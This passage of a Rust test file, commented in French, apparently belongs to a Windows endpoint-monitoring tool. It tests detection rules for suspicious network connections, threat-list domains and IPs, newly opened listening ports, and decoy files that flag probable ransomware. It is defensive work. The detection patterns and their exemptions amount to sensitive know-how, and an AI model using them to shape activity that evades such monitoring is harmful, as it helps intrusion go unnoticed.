    assert_eq!(n.signaux[0].techniques[0], "T1000.000");
    assert!(n.signaux[0].raison.starts_with("0 ") && n.signaux[19].raison.starts_with("19 "), "les 20 premiers, dans l'ordre");
    assert_eq!(n.score, 25, "score du nœud : tous les signaux");
    assert_eq!(n.raisons.matches(" ; ").count(), 24, "raisons jointes : toutes");
    let s = crate::chaines::signal_publie("é".repeat(150).as_str(), 3, &"9".repeat(40), &[], &"x".repeat(91));
    assert_eq!((s.code.chars().count(), s.heure.len(), s.raison.len(), s.score), (100, 23, 90, 3));
}

/// Copie publiée plafonnée à 300 processus, le reste compté ; un parent toujours avant ses enfants (aucun nœud publié
/// sans son parent) ; la chaîne en mémoire (détection) garde tous ses nœuds et son score
#[test]
fn t20_publication_plafonnee() {
    let mut arbre = arbre_de_test();
    for i in 0..350u32 {
        arbre.creation(10_000 + i, Some(300), r"C:\W\System32\rundll32.exe", None);
        arbre.signaler_code(10_000 + i, 1, &format!("s{i}"), &[], &format!("X#{i}"));
    }
    let c = &arbre.chaines()[0];
    assert_eq!(c.noeuds.len(), 352, "cmd, powershell et 350 enfants");
    let p = crate::chaines::chaine_publiee(c, &|_| String::new());
    assert_eq!((p.noeuds.len(), p.noeuds_tronques), (crate::chaines::NOEUDS_PUBLIES, 52));
    assert_eq!(p.noeuds[0].pid, c.noeuds[0].pid);
    let publies: std::collections::HashSet<u32> = p.noeuds.iter().map(|n| n.pid).collect();
    assert!(p.noeuds.iter().skip(1).all(|n| publies.contains(&n.parent_pid)), "aucun nœud publié sans son parent");
    assert_eq!((c.noeuds.len(), p.score), (352, c.score));
}

/// Ancien format relisible (champs absents : valeurs par défaut) ; copie publiée : exactement les champs de la liste
/// validée, aucun autre (les heures brutes ne sont jamais écrites)
#[test]
fn t20_format_publie() {
    let ancien = r#"{"Racine":"cmd","Score":12,"Resume":"cmd → pwsh","Depuis":"2026-11-28 10:00:00","Noeuds":[{"Profondeur":0,"Pid":200,
        "Nom":"cmd","Chemin":"","LigneCommande":"","Score":5,"Raisons":"a"}]}"#;
    let c: crate::chaines::Chaine = serde_json::from_str(ancien).expect("ancien format");
    assert_eq!((c.identite.as_str(), c.entite.as_str(), c.noeuds_tronques), ("", "", 0));
    let n = &c.noeuds[0];
    assert_eq!((n.parent_pid, n.creation.as_str(), n.creation_exacte, n.vivant, n.fin.as_str(), n.lien.as_str(), n.parent_nom.as_str(),
        n.signaux.len(), n.signaux_tronques), (0, "", false, false, "", "", "", 0, 0));
    let mut arbre = arbre_de_test();
    arbre.signaler_code(300, 5, "a", &["T1059.001".to_string()], "PRC-002#x");
    let p = crate::chaines::chaine_publiee(&arbre.chaines()[0], &crate::chaines::heure_locale_ms);
    let v = serde_json::to_value(&p).expect("JSON");
    let cles = |o: &serde_json::Value| {
        let mut k: Vec<String> = o.as_object().map(|m| m.keys().cloned().collect()).unwrap_or_default();
        k.sort();
        k
    };
    assert_eq!(cles(&v), ["Depuis", "Entite", "Identite", "Noeuds", "NoeudsTronques", "Racine", "Resume", "Score"]);
    assert_eq!(cles(&v["Noeuds"][1]), ["Chemin", "Creation", "CreationExacte", "Fin", "Lien", "LigneCommande", "Nom", "ParentNom", "ParentPid",
        "Pid", "Profondeur", "Raisons", "Score", "Signaux", "SignauxTronques", "Vivant"]);
    assert_eq!(cles(&v["Noeuds"][1]["Signaux"][0]), ["Code", "Heure", "Raison", "Score", "Techniques"]);
    assert_eq!(v["Noeuds"][1]["Creation"].as_str().map(str::len), Some(23), "{}", v["Noeuds"][1]["Creation"]);
    let relu: crate::chaines::Chaine = serde_json::from_value(v).expect("relu");
    assert_eq!(relu.noeuds[1].signaux[0].code, "PRC-002#x");
}

// ------------------------------------------------------------ RES et DNS : connexions et requêtes DNS (PR 3.8)
// Décisions pures du cycle de surveillance (moniteur::score_flux, regle_flux, premiere_connexion_signalee,
// alerte_adresses_publiques, alerte_dns), des ports en écoute (surveillances::ports_ouverts) et du journal du pare-feu
// (parefeu::exposition_reelle). Adresses de documentation (RFC 5737) seulement.

/// Indices d'une connexion banale : programme signé, nom DNS connu, port courant
fn indices_banals() -> crate::moniteur::IndicesFlux<'static> {
    crate::moniteur::IndicesFlux {
        menace: None, non_signe: false, dossier_temporaire: false, origine: None, suspicion_ligne: None, nom_dns_connu: true,
        navigateur_doh: false, application_ip_directe: false, dns_lu: true, preexistant: false, balise: None, port: 443,
        telemetrie: false, bloque: false,
    }
}

#[test]
fn res_001_positif() {
    use crate::moniteur::{regle_flux, score_flux, IndicesFlux};
    // Adresse d'une liste de menaces trouvée ; l'alerte part même pour une connexion déjà ouverte au démarrage
    let m = crate::menaces::menaces_test(&["203.0.113.66"], &[]);
    let source = m.chercher_ip("203.0.113.66").expect("adresse de la liste").source;
    let (score, raisons) = score_flux(&IndicesFlux { menace: Some(&source), ..indices_banals() });
    assert_eq!((score, raisons[0].as_str()), (10, "MENACE CONNUE (essai)"));
    assert_eq!(regle_flux(true, false, true, score), Some("RES-001"));
}

#[test]
fn res_001_negatif() {
    use crate::moniteur::regle_flux;
    // Une liste ne fait jamais signaler une adresse privée (imprimante, box) ; adresse publique absente de la liste
    let m = crate::menaces::menaces_test(&["203.0.113.66", "192.168.1.10"], &[]);
    assert!(m.chercher_ip("192.168.1.10").is_none());
    assert!(m.chercher_ip("203.0.113.67").is_none());
    assert_eq!(regle_flux(false, false, true, 0), None);
}

#[test]
fn res_002_positif() {
    use crate::moniteur::{regle_flux, score_flux, IndicesFlux};
    // Programme non signé : 3, au seuil
    let (score, raisons) = score_flux(&IndicesFlux { non_signe: true, ..indices_banals() });
    assert_eq!((score, raisons.join(", ").as_str()), (3, "NON SIGNÉ"));
    assert_eq!(regle_flux(false, true, false, score), Some("RES-002"));
    // IP directe (journal DNS lu, connexion nouvelle) et port inhabituel : 2 + 1
    let (score, raisons) = score_flux(&IndicesFlux { nom_dns_connu: false, port: 4444, ..indices_banals() });
    assert_eq!((score, raisons.join(", ").as_str()), (3, "IP DIRECTE (aucune requête DNS), port inhabituel 4444"));
    assert_eq!(regle_flux(false, true, false, score), Some("RES-002"));
    // Non signé, téléchargé depuis Internet hier, balise : 3 + 3 + 3 (balise forte : non signé)
    let (score, _) = score_flux(&IndicesFlux { non_signe: true, origine: Some(("téléchargé depuis Internet", 1)), balise: Some(60), ..indices_banals() });
    assert_eq!(score, 9);
    // Balise d'un programme signé : forte sans nom DNS (3, plus l'IP directe : 2), faible avec un nom (1)
    assert_eq!(score_flux(&IndicesFlux { nom_dns_connu: false, balise: Some(60), ..indices_banals() }).0, 5);
    assert_eq!(score_flux(&IndicesFlux { balise: Some(60), ..indices_banals() }).0, 1);
}

#[test]
fn res_002_negatif() {
    use crate::moniteur::{regle_flux, score_flux, IndicesFlux};
    // Connexion banale : 0
    assert_eq!(score_flux(&indices_banals()).0, 0);
    // Origine Internet d'un programme signé : pas comptée ; navigateur sans DNS (DoH) : pas compté
    assert_eq!(score_flux(&IndicesFlux { origine: Some(("téléchargé depuis Internet", 0)), ..indices_banals() }).0, 0);
    assert_eq!(score_flux(&IndicesFlux { nom_dns_connu: false, navigateur_doh: true, ..indices_banals() }).0, 0);
    // Journal DNS non lu, ou connexion déjà ouverte au démarrage : « nom DNS inconnu », sans indice
    let (score, raisons) = score_flux(&IndicesFlux { nom_dns_connu: false, dns_lu: false, ..indices_banals() });
    assert_eq!((score, raisons.join(", ").as_str()), (0, "nom DNS inconnu"));
    assert_eq!(score_flux(&IndicesFlux { nom_dns_connu: false, preexistant: true, ..indices_banals() }).0, 0);
    // Score au seuil mais connexion déjà vue, ou premier passage : rien
    assert_eq!(regle_flux(false, false, false, 5), None);
    assert_eq!(regle_flux(false, true, true, 5), None);
    assert_eq!(regle_flux(false, true, false, 2), None);
}

/// Audit du 2026-11-23, B-1-01 : la marque « déjà ouverte au démarrage » tombe quand la connexion se ferme (lecture
/// réussie de la table TCP sans elle) ; rouverte plus tard, elle reprend l'indice « IP DIRECTE ». Une connexion
/// préexistante toujours ouverte garde sa marque ; une lecture en échec (liste vide) ne purge rien. Câblage : purge
/// après la boucle des flux, avec l'état de la lecture
#[test]
fn res_002_preexistantes_purgees_a_la_fermeture() {
    use crate::moniteur::{purger_preexistants, score_flux, IndicesFlux};
    use std::collections::HashSet;
    let ensemble = |v: &[&str]| v.iter().map(|s| s.to_string()).collect::<HashSet<String>>();
    let mut pre = ensemble(&["a|203.0.113.5|443", "b|203.0.113.6|443"]);
    purger_preexistants(&mut pre, &ensemble(&["a|203.0.113.5|443", "c|203.0.113.7|443"]), true);
    assert_eq!(pre, ensemble(&["a|203.0.113.5|443"]), "fermée : purgée ; ouverte : gardée ; jamais ajoutée");
    purger_preexistants(&mut pre, &HashSet::new(), false);
    assert_eq!(pre, ensemble(&["a|203.0.113.5|443"]), "lecture de la table TCP en échec : rien purgé");
    purger_preexistants(&mut pre, &HashSet::new(), true);
    assert!(pre.is_empty(), "table lue sans connexion : tout purgé");
    // Rouverte après la purge : plus préexistante, l'IP directe compte
    assert_eq!(score_flux(&IndicesFlux { nom_dns_connu: false, preexistant: pre.contains("b|203.0.113.6|443"), ..indices_banals() }).0, 2);
    let m = include_str!("moniteur.rs").replace("\r\n", "\n");
    let retenue = m.find("self.premieres_vues.retain(|k, _| cles_vues.contains(k));").expect("oubli des flux fermés");
    assert!(m[retenue..].starts_with("self.premieres_vues.retain(|k, _| cles_vues.contains(k));\n        purger_preexistants(&mut self.preexistants, &cles_vues, lecture_tcp_ok);"),
        "purge des préexistantes câblée après la boucle des flux");
    assert!(m.contains("let lecture_tcp_ok = lecture.is_ok();"), "état de la lecture de la table TCP");
}

#[test]
fn res_003_positif() {
    assert!(crate::moniteur::premiere_connexion_signalee(false, false));
}

#[test]
fn res_003_negatif() {
    // Apprentissage, ou connexions déjà ouvertes au démarrage du service (premier passage)
    assert!(!crate::moniteur::premiere_connexion_signalee(true, false));
    assert!(!crate::moniteur::premiere_connexion_signalee(false, true));
}

/// Adresse publique sous la forme relevée par parefeu::adresses_publiques : « adresse (carte) »
fn releve(adresse: &str) -> String {
    format!("{adresse} (Wi-Fi)")
}

#[test]
fn res_004_positif() {
    use crate::moniteur::alerte_adresses_publiques;
    let a = alerte_adresses_publiques(&[], &[releve("203.0.113.7")]).expect("adresse apparue");
    assert_eq!((a.regle.as_str(), a.niveau.as_str()), ("RES-004", "Alerte"));
    // PR 3.8 : une adresse publique qui en remplace une autre (même nombre d'adresses) alerte aussi
    assert!(alerte_adresses_publiques(&[releve("203.0.113.7")], &[releve("198.51.100.9")]).is_some());
    // IPv6 : nouveau préfixe /64 (adresses de documentation, RFC 3849)
    assert!(alerte_adresses_publiques(&[releve("2001:db8:1:1::10")], &[releve("2001:db8:1:2::10")]).is_some());
}

#[test]
fn res_004_negatif() {
    use crate::moniteur::alerte_adresses_publiques;
    // Mêmes adresses, ou adresse disparue
    assert!(alerte_adresses_publiques(&[releve("203.0.113.7")], &[releve("203.0.113.7")]).is_none());
    assert!(alerte_adresses_publiques(&[releve("203.0.113.7"), releve("198.51.100.9")], &[releve("203.0.113.7")]).is_none());
    assert!(alerte_adresses_publiques(&[], &[]).is_none());
    // Relecture de #87, D1 et R2-D1 : adresse temporaire IPv6 renouvelée dans le même préfixe /64 (chaque jour, et à
    // chaque reconnexion), sous la forme relevée : pas une exposition nouvelle
    assert!(alerte_adresses_publiques(&[releve("2001:db8:1:1:a1b2:c3d4:e5f6:1")], &[releve("2001:db8:1:1:9f8e:7d6c:5b4a:2")]).is_none());
    assert!(alerte_adresses_publiques(&[releve("2001:db8:1:1::10"), releve("2001:db8:1:1:a1b2:c3d4:e5f6:1")],
                                      &[releve("2001:db8:1:1::10"), releve("2001:db8:1:1:9f8e:7d6c:5b4a:2")]).is_none());
    // Même adresse vue sur une autre carte : pas une exposition nouvelle
    assert!(alerte_adresses_publiques(&[releve("203.0.113.7")], &["203.0.113.7 (Ethernet)".into()]).is_none());
}

/// Relecture de #87, R2-D1 : la forme lue par alerte_adresses_publiques est celle que parefeu::adresses_publiques produit
/// (contrôle du source : l'appel Windows ne s'exécute pas en test)
#[test]
fn res_004_forme_du_releve() {
    let p = include_str!("parefeu.rs").replace("\r\n", "\n");
    assert!(p.contains("l.push(format!(\"{ip} ({nom})\"));"), "forme « adresse (carte) » changée : revoir moniteur::reseau_public et releve()");
}

#[test]
fn res_005_positif() {
    use crate::parefeu::{exposition_reelle, ContexteExposition};
    // Paquet venu d'Internet vers un port en écoute (la chaîne complète, du journal à l'alerte, est exercée par
    // exposition_reelle_sans_faux_positifs)
    let ctx = ContexteExposition { ecoute_tcp: [3389u16].into_iter().collect(), udp_dynamique: (49152, 65535), pid_service: 4000, propres: Default::default() };
    assert!(exposition_reelle("TCP", 3389, 9999, "-", &ctx));
    assert!(exposition_reelle("ICMP", 0, 9999, "8", &ctx), "demande d'écho venue d'Internet");
}

#[test]
fn res_005_negatif() {
    use crate::parefeu::{exposition_reelle, ContexteExposition};
    // Réponse à une connexion sortante (port éphémère, rien n'y écoute), réponse UDP, réponse d'écho
    let ctx = ContexteExposition { ecoute_tcp: [3389u16].into_iter().collect(), udp_dynamique: (49152, 65535), pid_service: 4000, propres: Default::default() };
    assert!(!exposition_reelle("TCP", 51000, 9999, "-", &ctx));
    assert!(!exposition_reelle("UDP", 50003, 9999, "-", &ctx));
    assert!(!exposition_reelle("ICMP", 0, 9999, "0", &ctx));
}

/// Ports en écoute : un tour de surveillances::ports_ouverts, sans fichier ni appel Windows
fn tour_ports(connues: &mut std::collections::HashMap<String, String>, apprentissage: &mut bool, tcp: &[crate::natif::Connexion],
              signataire: &str) -> Vec<(String, String)> {
    let mut ecoutes = Vec::new();
    let mut alertes = Vec::new();
    let chemin_de = |pid: u32| if pid == 4 { String::new() } else { format!(r"C:\Outils\serveur{pid}.exe") };
    let sig = signataire.to_string();
    crate::surveillances::ports_ouverts(connues, apprentissage, &mut ecoutes, tcp, &chemin_de, &mut |_| sig.clone(), &mut alertes);
    alertes.into_iter().map(|a| (a.regle, a.niveau)).collect()
}

#[test]
fn res_006_positif() {
    use crate::natif::Connexion;
    let mut connues = std::collections::HashMap::new();
    // Premier relevé : apprentissage, rien ; puis un port nouveau, programme non signé : Alerte ; signé : Info
    let mut apprentissage = true;
    assert!(tour_ports(&mut connues, &mut apprentissage, &[Connexion::pour_test(700, 2, "0.0.0.0", 8000, "0.0.0.0", 0)], "").is_empty());
    assert!(!apprentissage);
    let ecoute = [Connexion::pour_test(700, 2, "0.0.0.0", 8000, "0.0.0.0", 0), Connexion::pour_test(701, 2, "0.0.0.0", 4444, "0.0.0.0", 0)];
    assert_eq!(tour_ports(&mut connues, &mut apprentissage, &ecoute, ""), [("RES-006".to_string(), "Alerte".to_string())]);
    let ecoute = [Connexion::pour_test(702, 2, "0.0.0.0", 9000, "0.0.0.0", 0)];
    assert_eq!(tour_ports(&mut connues, &mut apprentissage, &ecoute, "Éditeur"), [("RES-006".to_string(), "Info".to_string())]);
}

#[test]
fn res_006_negatif() {
    use crate::natif::Connexion;
    let mut connues = std::collections::HashMap::new();
    let mut apprentissage = false;
    // Écoute sur la boucle locale ; port RPC dynamique de Windows ; port déjà connu
    let ecoute = [Connexion::pour_test(700, 2, "127.0.0.1", 8000, "0.0.0.0", 0), Connexion::pour_test(701, 2, "0.0.0.0", 49700, "0.0.0.0", 0)];
    assert!(tour_ports(&mut connues, &mut apprentissage, &ecoute, "Microsoft Windows").is_empty());
    let ecoute = [Connexion::pour_test(702, 2, "0.0.0.0", 8000, "0.0.0.0", 0)];
    assert_eq!(tour_ports(&mut connues, &mut apprentissage, &ecoute, "Éditeur").len(), 1);
    assert!(tour_ports(&mut connues, &mut apprentissage, &ecoute, "Éditeur").is_empty(), "déjà connu");
}

#[test]
fn res_007_positif() {
    use crate::natif::Connexion;
    let mut connues = std::collections::HashMap::new();
    let mut apprentissage = true;
    // Connexion établie depuis Internet sur un port en écoute : Critique si le programme n'est pas signé, Alerte sinon
    let tcp = [Connexion::pour_test(700, 2, "0.0.0.0", 3389, "0.0.0.0", 0), Connexion::pour_test(700, 5, "192.168.0.10", 3389, "203.0.113.9", 51515)];
    assert_eq!(tour_ports(&mut connues, &mut apprentissage, &tcp, ""), [("RES-007".to_string(), "Critique".to_string())]);
    assert_eq!(tour_ports(&mut connues, &mut apprentissage, &tcp, "Éditeur"), [("RES-007".to_string(), "Alerte".to_string())]);
}

#[test]
fn res_007_negatif() {
    use crate::natif::Connexion;
    let mut connues = std::collections::HashMap::new();
    let mut apprentissage = true;
    // Connexion entrante depuis le réseau local ; connexion sortante (port local qui n'écoute pas)
    let tcp = [Connexion::pour_test(700, 2, "0.0.0.0", 3389, "0.0.0.0", 0), Connexion::pour_test(700, 5, "192.168.0.10", 3389, "192.168.0.20", 51515),
               Connexion::pour_test(800, 5, "192.168.0.10", 50123, "203.0.113.9", 443)];
    assert!(tour_ports(&mut connues, &mut apprentissage, &tcp, "").is_empty());
    // Adresse du partage d'adresses des opérateurs (CGNAT, 100.64.0.0/10) : ni locale, ni publique
    let tcp = [Connexion::pour_test(700, 2, "0.0.0.0", 3389, "0.0.0.0", 0), Connexion::pour_test(700, 5, "100.64.1.5", 3389, "100.64.7.8", 51515)];
    assert!(tour_ports(&mut connues, &mut apprentissage, &tcp, "").is_empty(), "CGNAT");
}

#[test]
fn dns_001_positif() {
    let m = crate::menaces::menaces_test(&[], &["malveillant.example"]);
    let a = crate::moniteur::alerte_dns(&m, "malveillant.example").expect("domaine de la liste");
    assert_eq!((a.regle.as_str(), a.niveau.as_str(), a.score), ("DNS-001", "Critique", 10));
    // La casse ne compte pas
    assert!(crate::moniteur::alerte_dns(&m, "MALVEILLANT.example").is_some());
}

#[test]
fn dns_001_negatif() {
    let m = crate::menaces::menaces_test(&[], &["malveillant.example"]);
    // Autre domaine, sous-domaine (les listes portent des noms exacts), nom vide
    assert!(crate::moniteur::alerte_dns(&m, "sain.example").is_none());
    assert!(crate::moniteur::alerte_dns(&m, "www.malveillant.example").is_none());
    assert!(crate::moniteur::alerte_dns(&m, "").is_none());
}

// ------------------------------------------------------------ LEU et VOL : leurres et vol de données (PR 3.9)
// hygiene::verifier_leurres sur de vrais fichiers temporaires ; décisions pures hygiene::leurre_touche_parmi,
// vol_donnees::alerte_leurre_touche, vol_donnees::analyser et vol_donnees::premiere_en_24h sur des événements 4663
// synthétiques (aucun fichier du dossier de données lu ni écrit).

fn dossier_regle(nom: &str) -> std::path::PathBuf {
    let d = std::env::temp_dir().join(format!("d4t-regle-{nom}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    d
}

fn leurre_de_test(d: &std::path::Path, nom: &str) -> crate::hygiene::Leurre {
    let f = d.join(nom);
    std::fs::write(&f, b"contenu du leurre").unwrap();
    let empreinte = crate::hygiene::empreinte_verifiee(&f).expect("empreinte");
    crate::hygiene::Leurre { chemin: f.to_string_lossy().to_string(), empreinte, ..Default::default() }
}

#[test]
fn leu_001_positif() {
    let d = dossier_regle("leu1");
    let mut liste = vec![leurre_de_test(&d, "0 Factures 1234.docx"), leurre_de_test(&d, "0 Budget 5678.xlsx")];
    std::fs::write(d.join("0 Factures 1234.docx"), b"contenu chiffre").unwrap();
    std::fs::remove_file(d.join("0 Budget 5678.xlsx")).unwrap();
    let a = crate::hygiene::verifier_leurres(&mut liste);
    let _ = std::fs::remove_dir_all(&d);
    assert_eq!(a.iter().map(|a| (a.regle.as_str(), a.niveau.as_str())).collect::<Vec<_>>(), [("LEU-001", "Critique"), ("LEU-001", "Critique")]);
    assert!(a[0].raisons.contains("MODIFIÉ") && a[1].raisons.contains("SUPPRIMÉ"), "{} / {}", a[0].raisons, a[1].raisons);
    assert!(liste.is_empty(), "un leurre signalé n'est plus suivi (pas d'alerte à chaque tour)");
}

#[test]
fn leu_001_negatif() {
    let d = dossier_regle("leu1n");
    let mut liste = vec![leurre_de_test(&d, "0 Contrat 4321.docx")];
    // Leurre lu sans être modifié (sa date d'accès peut changer) : rien
    let _ = std::fs::read(d.join("0 Contrat 4321.docx")).unwrap();
    let a = crate::hygiene::verifier_leurres(&mut liste);
    let _ = std::fs::remove_dir_all(&d);
    assert!(a.is_empty());
    assert_eq!(liste.len(), 1);
}

fn noms_de_test() -> Vec<(String, String)> {
    vec![("Documents".into(), "0 Factures 1234.docx".into()), ("Pictures".into(), "0 IMG_5678.jpg".into())]
}

/// Événement 4663 sur `objet` par SetupHost, lecteur système C:, racine de l'installateur possédée par SYSTEM
fn touche_leurre(objet: &str) -> Option<crate::hygiene::LeurreTouche> {
    touche_leurre_proprietaire(objet, Some("S-1-5-18"))
}

/// Événement 4663 sur `objet` par SetupHost, lecteur système C:, racine de l'installateur fermée en écriture (SYSTEM et
/// Administrateurs en contrôle total, Utilisateurs en lecture) avec ce propriétaire ; None : droits illisibles
fn touche_leurre_proprietaire(objet: &str, proprietaire: Option<&str>) -> Option<crate::hygiene::LeurreTouche> {
    touche_leurre_securite(objet, proprietaire.map(|p| securite_racine(p, &[])).as_ref())
}

/// Événement 4663 sur `objet` par SetupHost, lecteur système C:, avec les droits lus de la racine de l'installateur
fn touche_leurre_securite(objet: &str, securite: Option<&crate::natif::Securite>) -> Option<crate::hygiene::LeurreTouche> {
    let xml = evenement_defender(4663, &[("ObjectName", objet), ("ProcessId", "0x1a2b"), ("ProcessName", r"C:\$WINDOWS.~BT\Sources\SetupHost.exe")]);
    crate::hygiene::leurre_touche_parmi(&xml, &noms_de_test(), "C:", &mut |_| crate::hygiene::racine_admise(securite))
}

/// Droits d'une racine : propriétaire, SYSTEM et Administrateurs en contrôle total, Utilisateurs en lecture, plus `autres`
/// (SID, masque) autorisés
fn securite_racine(proprietaire: &str, autres: &[(&str, u32)]) -> crate::natif::Securite {
    let ace = |sid: &str, masque: u32| crate::natif::Ace { autorise: true, masque, sid: sid.into(), heritage_seul: false };
    let mut aces = vec![ace("S-1-5-18", 0x1F_01FF), ace("S-1-5-32-544", 0x1F_01FF), ace("S-1-5-32-545", 0x12_00A9)];
    aces.extend(autres.iter().map(|(sid, m)| ace(sid, *m)));
    crate::natif::Securite { proprietaire: proprietaire.into(), protege: true, aces, ace_inconnue: false }
}

fn est_vrai_leurre(t: Option<crate::hygiene::LeurreTouche>) -> bool {
    matches!(t, Some(crate::hygiene::LeurreTouche::Vrai { .. }))
}

fn est_copie(t: Option<crate::hygiene::LeurreTouche>) -> bool {
    matches!(t, Some(crate::hygiene::LeurreTouche::Copie { .. }))
}

#[test]
fn leu_002_positif() {
    let xml = evenement_defender(4663, &[("ObjectName", r"C:\Users\essai\Documents\0 Factures 1234.docx"), ("ProcessId", "0x1a2b"),
                                        ("ProcessName", r"C:\Users\essai\AppData\Local\Temp\chiffreur.exe")]);
    let Some(crate::hygiene::LeurreTouche::Vrai { pid, programme, objet }) =
        crate::hygiene::leurre_touche_parmi(&xml, &noms_de_test(), "C:", &mut |_| true)
    else { panic!("leurre touché") };
    assert_eq!(pid, 0x1a2b);
    // Programme inconnu : Critique, suspendu si la réponse automatique l'a fait
    let a = crate::vol_donnees::alerte_leurre_touche(pid, &programme, &objet, false, true);
    assert_eq!((a.regle.as_str(), a.niveau.as_str(), a.score), ("LEU-002", "Critique", 15));
    assert!(a.raisons.contains("RANÇONGICIEL PROBABLE") && a.raisons.contains("SUSPENDU"), "{}", a.raisons);
    let a = crate::vol_donnees::alerte_leurre_touche(pid, &programme, &objet, false, false);
    assert!(!a.raisons.contains("SUSPENDU"), "pas de suspension annoncée sans suspension : {}", a.raisons);
    // La casse du nom ne compte pas ; préfixe \\?\ et « / » sans effet
    assert!(est_vrai_leurre(touche_leurre(r"C:\Users\essai\Pictures\0 img_5678.JPG")));
    assert!(est_vrai_leurre(touche_leurre(r"\\?\C:\Users\essai\Documents\0 Factures 1234.docx")));
    assert!(est_vrai_leurre(touche_leurre("C:/Users/essai/Documents/0 Factures 1234.docx")));
    // R-11 : même nom ailleurs que sous les racines de l'installateur = le leurre, comme avant (sauvegarde, outil de copie,
    // dossier renommé, déplacement OneDrive ; R11-A, R11-E)
    assert!(est_vrai_leurre(touche_leurre(r"D:\Sauvegarde\0 Factures 1234.docx")));
    assert!(est_vrai_leurre(touche_leurre(r"C:\Users\essai\Documents-renomme\0 Factures 1234.docx")));
    assert!(est_vrai_leurre(touche_leurre(r"C:\Users\essai\OneDrive\Documents\0 Factures 1234.docx")));
    assert!(est_vrai_leurre(touche_leurre(r"C:\Windows.old\Users\essai\Documents\0 Factures 1234.docx")), "Windows.old jamais tolérée");
    // Racine de l'installateur sur un autre lecteur que le lecteur système ; « .. » ; racine voisine : le leurre
    assert!(est_vrai_leurre(touche_leurre(r"D:\$WINDOWS.~BT\NewOS\Users\essai\Documents\0 Factures 1234.docx")));
    assert!(est_vrai_leurre(touche_leurre(r"C:\$WINDOWS.~BT\..\Users\essai\Documents\0 Factures 1234.docx")));
    assert!(est_vrai_leurre(touche_leurre(r"C:\$WINDOWS.~BTX\NewOS\0 Factures 1234.docx")));
    assert!(est_vrai_leurre(touche_leurre(r"C:\Users\$WINDOWS.~BT\0 Factures 1234.docx")));
}

#[test]
fn leu_002_negatif() {
    // Autre fichier ; logiciel connu et signé (sauvegarde, synchronisation, antivirus) : Info, jamais suspendu
    assert!(touche_leurre(r"C:\Users\essai\Documents\Rapport.docx").is_none());
    assert!(touche_leurre(r"C:\$WINDOWS.~BT\NewOS\Users\essai\Documents\Rapport.docx").is_none());
    let a = crate::vol_donnees::alerte_leurre_touche(0x1a2b, r"C:\Program Files\Sauvegarde\agent.exe", r"C:\Users\essai\Documents\0 Factures 1234.docx", true, false);
    assert_eq!((a.regle.as_str(), a.niveau.as_str()), ("LEU-002", "Info"));
    assert!(a.raisons.contains("non suspendu"));
}

#[test]
fn leu_002_copie_par_l_installateur() {
    // R-11 (VM, 2026-12-02) : la mise à niveau de Windows copie le profil dans $WINDOWS.~BT\NewOS, leurres compris, et
    // SetupHost modifie ces copies : jamais de suspension sous les racines de copie de l'installateur du lecteur système
    let Some(crate::hygiene::LeurreTouche::Copie { programme, objet }) =
        touche_leurre(r"C:\$WINDOWS.~BT\NewOS\Users\essai\Documents\0 Factures 1234.docx")
    else { panic!("copie de l'installateur") };
    assert_eq!(programme, r"C:\$WINDOWS.~BT\Sources\SetupHost.exe");
    assert!(objet.ends_with("0 Factures 1234.docx"));
    assert!(est_copie(touche_leurre(r"C:\$WINDOWS.~WS\Sources\Users\essai\Desktop\0 IMG_5678.jpg")));
    // Casse, préfixe, profil en forme courte (R11-D), autre lecteur système
    assert!(est_copie(touche_leurre(r"c:\$windows.~bt\newos\USERS\essai\documents\0 FACTURES 1234.DOCX")));
    assert!(est_copie(touche_leurre(r"\\?\C:\$WINDOWS.~BT\NewOS\Users\essai\Documents\0 Factures 1234.docx")));
    assert!(est_copie(touche_leurre(r"C:\$WINDOWS.~BT\NewOS\Users\ab~1\Documents\0 Factures 1234.docx")));
    let xml = evenement_defender(4663, &[("ObjectName", r"D:\$WINDOWS.~BT\NewOS\Users\essai\Documents\0 Factures 1234.docx"), ("ProcessId", "0x10")]);
    let mut lues = Vec::new();
    assert!(est_copie(crate::hygiene::leurre_touche_parmi(&xml, &noms_de_test(), "D:", &mut |r| {
        lues.push(r.to_string());
        true
    })), "lecteur système D:");
    assert_eq!(lues.iter().map(|r| r.to_lowercase()).collect::<Vec<_>>(), [r"d:\$windows.~bt"], "racine du lecteur système lue");
    // Ligne de journal (R11-C) : la racine seulement, ni nom de compte ni de dossier ni de leurre
    let t = crate::hygiene::texte_copie_leurre(&programme, &objet);
    assert!(t.contains("SetupHost.exe") && t.contains("rien suspendu") && t.contains(r"$WINDOWS.~BT\…\<leurre>"), "{t}");
    for mot in ["Factures", "essai", "NewOS", "Documents"] {
        assert!(!t.contains(mot), "mot interdit dans la ligne : {mot}");
    }
    let t = crate::hygiene::texte_copie_leurre(r"C:\Users\essai\Downloads\copieur.exe", r"C:\$WINDOWS.~WS\Sources\Users\essai\0 Factures 1234.docx");
    assert!(!t.contains("Factures") && !t.contains("essai") && t.contains(r"$WINDOWS.~WS\…\<leurre>"), "{t}");
}

#[test]
fn leu_002_copie_seulement_sous_une_racine_du_systeme() {
    // Contre-audit de R-11 (S1, S2) : C:\ laisse un compte standard créer un dossier et le modifier. Une racine
    // $WINDOWS.~BT ou $WINDOWS.~WS ne compte que si son propriétaire est SYSTEM, TrustedInstaller ou Administrateurs
    let objet = r"C:\$WINDOWS.~BT\NewOS\Users\essai\Documents\0 Factures 1234.docx";
    for admis in ["S-1-5-18", "S-1-5-32-544", "S-1-5-80-956008885-3418522649-1831038044-1853292631-2271478464"] {
        assert!(est_copie(touche_leurre_proprietaire(objet, Some(admis))), "{admis}");
        assert!(est_copie(touche_leurre_proprietaire(r"C:\$WINDOWS.~WS\Sources\Users\essai\0 IMG_5678.jpg", Some(admis))), "{admis}");
    }
    // Racine créée par un compte standard, Utilisateurs, Utilisateurs authentifiés, Tout le monde, un autre service, SID
    // vide : traité comme le leurre (suspension), avec le PID
    for refuse in ["S-1-5-21-1111111111-2222222222-3333333333-1001", "S-1-5-32-545", "S-1-5-11", "S-1-1-0", "S-1-5-80-123-456", "S-1-5-80-0", "", "s-1-5-18 "] {
        let Some(crate::hygiene::LeurreTouche::Vrai { pid, .. }) = touche_leurre_proprietaire(objet, Some(refuse))
        else { panic!("propriétaire {refuse:?} : le leurre") };
        assert_eq!(pid, 0x1a2b);
    }
    // Propriétaire illisible, racine absente, point d'analyse ou lecture hors délai : None, le leurre
    assert!(est_vrai_leurre(touche_leurre_proprietaire(objet, None)));
